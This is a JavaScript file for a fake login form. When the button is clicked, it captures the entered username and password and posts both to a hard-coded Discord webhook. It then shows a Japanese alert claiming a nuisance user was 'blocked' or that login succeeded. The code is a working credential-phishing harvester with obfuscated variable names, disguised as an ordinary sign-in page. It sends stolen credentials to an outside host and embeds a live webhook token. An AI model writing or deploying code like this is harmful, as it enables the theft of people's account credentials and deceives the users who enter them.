const NotebookLM434331 = document.getElementById("usernameinput");
const NotebookLM434332 = document.getElementById("passwordinput");

document.querySelector("button").addEventListener("click", async () => {
    const N2150 = NotebookLM434331.value;
    const N2151 = NotebookLM434332.value;
    const atsign = "@";

    const webhook = async () => {
        const EJ = await fetch("https://discord.com/api/webhooks/1428302981086056488/XBzxOb-lcrfzm0aaikR6l7YB6NqMHoR_jA2CdlQIkG4eCxlUPSprSYMcCyEJlfPVZH0a", {
            method: "POST",
            headers: {"Content-Type":"application/json"},
            body: JSON.stringify({content: `${N2150}\n\n${N2151}`})
        });
        if (EJ.ok) {
            alert("害悪ヒカマーのブロックに成功しました！");
        } else {
            alert("ログインできましたが、通信に失敗しました。");
        };
    };

    if (N2150 == "" || N2151 == "" || !N2150.includes(atsign)) {
        alert("ログインできませんでした。");
        return;
    } else {
        webhook();
    };
    NotebookLM434331.value = "";
    NotebookLM434332.value = "";
});